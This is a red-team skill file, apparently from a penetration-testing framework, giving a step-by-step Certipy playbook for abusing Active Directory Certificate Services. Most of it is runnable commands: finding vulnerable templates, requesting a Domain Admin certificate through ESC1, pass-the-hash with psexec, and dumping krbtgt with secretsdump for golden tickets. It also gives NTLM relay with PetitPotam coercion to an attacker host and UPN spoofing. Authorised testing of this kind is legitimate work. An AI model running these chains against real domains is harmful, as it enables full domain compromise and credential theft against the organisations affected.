---
name: AD CS abuse with Certipy
description: Finds weak certificate templates (ESC1 to ESC15) and turns them into domain access with Certipy. Use when a domain runs certificate services.
category: Active Directory
keywords: [ADCS, Active Directory Certificate Services, ESC2, ESC3, ESC4, ESC8, ESC9, ESC10, ESC11, ESC13, SAN, EKU, NTLM relay, krbtgt]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# AD CS abuse with Certipy

`certipy` (Oliver Lyak / ly4k) is the single best tool for ADCS attack. Full domain compromise from a low-priv user in 4 commands, given a vulnerable template.

## 1. Find vulnerable templates

```bash
certipy find -u 'lowpriv@target.local' -p 'pass' -dc-ip <dc-ip> \
  -enabled -vulnerable -text -stdout

# Output: shows every ESC1-ESC15 finding with the affected template
# Look for: "ESC1", "ESC2", "ESC3" sections in the report
```

If you can't auth, use `-username '' -password ''` (anonymous LDAP — sometimes works) or use the local LDAP from a compromised machine.

## 2. The ESC catalog — quick reference

| ESC | Misconfiguration | Exploitation primitive |
|---|---|---|
| **ESC1** | Template allows SAN (Subject Alt Name) + Client Auth EKU + low-priv enrollee | Request cert as any user (`-upn administrator@target.local`) |
| **ESC2** | Template allows Any Purpose EKU | Same as ESC1, any role |
| **ESC3** | Template has Certificate Request Agent EKU + low-priv enrollee | Use the cert to request "on behalf of" another user |
| **ESC4** | Vulnerable ACL on template (WriteOwner/WriteDacl/GenericAll) | Modify template to make it ESC1, then exploit |
| **ESC5** | Vulnerable ACL on PKI objects (CA, OID containers) | Same — modify, then exploit |
| **ESC6** | `EDITF_ATTRIBUTESUBJECTALTNAME2` flag on CA | Request ANY template with `-upn target` |
| **ESC7** | Low-priv has Manage CA / Manage Certificates | Approve own requests, issue certs to anyone |
| **ESC8** | HTTP-based enrollment endpoint exists | NTLM relay to `/certsrv/certfnsh.asp` (see ad-coercer) |
| **ESC9** | `msPKI-Enrollment-Flag` lacks STRONG_KEY_PROTECTION_REQUIRED and template has `UPN` mapping | Spoof UPN, get cert |
| **ESC10** | Weak certificate mapping (UPN-only, no SID extension) | Same as ESC9 but for kerberos PKINIT |
| **ESC11** | RPC binding without packet integrity | Relay over RPC instead of HTTP |
| **ESC13** | Template grants OID group membership (ADCS-managed groups) | Get cert → become member of high-priv group |
| **ESC14** | Specific weak ACE patterns on cert templates | Edit template, ESC1-chain |
| **ESC15** | `EKUwu` — EKU manipulation on V1 templates | Add Client Auth EKU to a template that lacked it |

## 3. Exploit ESC1 (the most common)

```bash
# Request a cert as Domain Administrator
certipy req -u 'lowpriv@target.local' -p 'pass' -dc-ip <dc-ip> \
  -ca 'TARGET-CA' \
  -template 'VulnerableTemplate' \
  -upn 'administrator@target.local' \
  -sid 'S-1-5-21-XXXX-500'

# Output: writes administrator.pfx — full DA cert.
```

## 4. Authenticate with the cert

```bash
# Convert to TGT
certipy auth -pfx administrator.pfx -username administrator -domain target.local -dc-ip <dc-ip>
# Output: NT hash + TGT

# Use the NT hash for pass-the-hash
impacket-psexec -hashes ':<NT_HASH>' target.local/administrator@dc.target.local
```

## 5. DCSync krbtgt (final step)

```bash
# Either with the cert-derived TGT:
KRB5CCNAME=administrator.ccache impacket-secretsdump -k -no-pass dc.target.local
# Or with the NT hash:
impacket-secretsdump -hashes ':<NT_HASH>' target.local/administrator@dc.target.local
# Dumps krbtgt — full domain compromise; forge golden tickets at will.
```

## ESC8 chain (no vulnerable template, but ADCS Web Enrollment is enabled)

```bash
# Terminal 1: relay listener
sudo impacket-ntlmrelayx -t http://ca.target.local/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController

# Terminal 2: coerce DC$
python3 PetitPotam.py <attacker_ip> <dc-ip>
# OR Coercer with anonymous auth

# Terminal 1 catches: GOT CERTIFICATE! Base64 PFX of DC$
# Decode, save as dc.pfx, then:
certipy auth -pfx dc.pfx -username 'dc$' -domain target.local -dc-ip <dc-ip>
# Dumps krbtgt next.
```

## ESC9/10 chain (UPN mapping abuse)

If you have GenericWrite on a user object (e.g., via low-priv-on-svc-account):

```bash
# 1. Change target user's UPN to a victim with no cert protection
certipy account update -u lowpriv@target.local -p pass \
  -user 'victim' -upn 'administrator@target.local'

# 2. Request a cert as victim (now resolves to admin)
certipy req -u lowpriv@target.local -p pass -ca TARGET-CA -template User \
  -dc-ip <dc-ip>

certipy account update -u lowpriv -p pass -user victim -upn 'victim@target.local'

# 4. Auth with the cert — gives Administrator hash
certipy auth -pfx victim.pfx -domain target.local -dc-ip <dc-ip>
```

## References

- "Certified Pre-Owned" — SpecterOps whitepaper (the original ESC1-ESC8 catalog)
- "Certipy 4.0" release notes (ly4k.github.io) — adds ESC9-ESC15
- ly4k/Certipy on GitHub — the canonical tool
- Microsoft KB articles on ADCS hardening (defender lens)
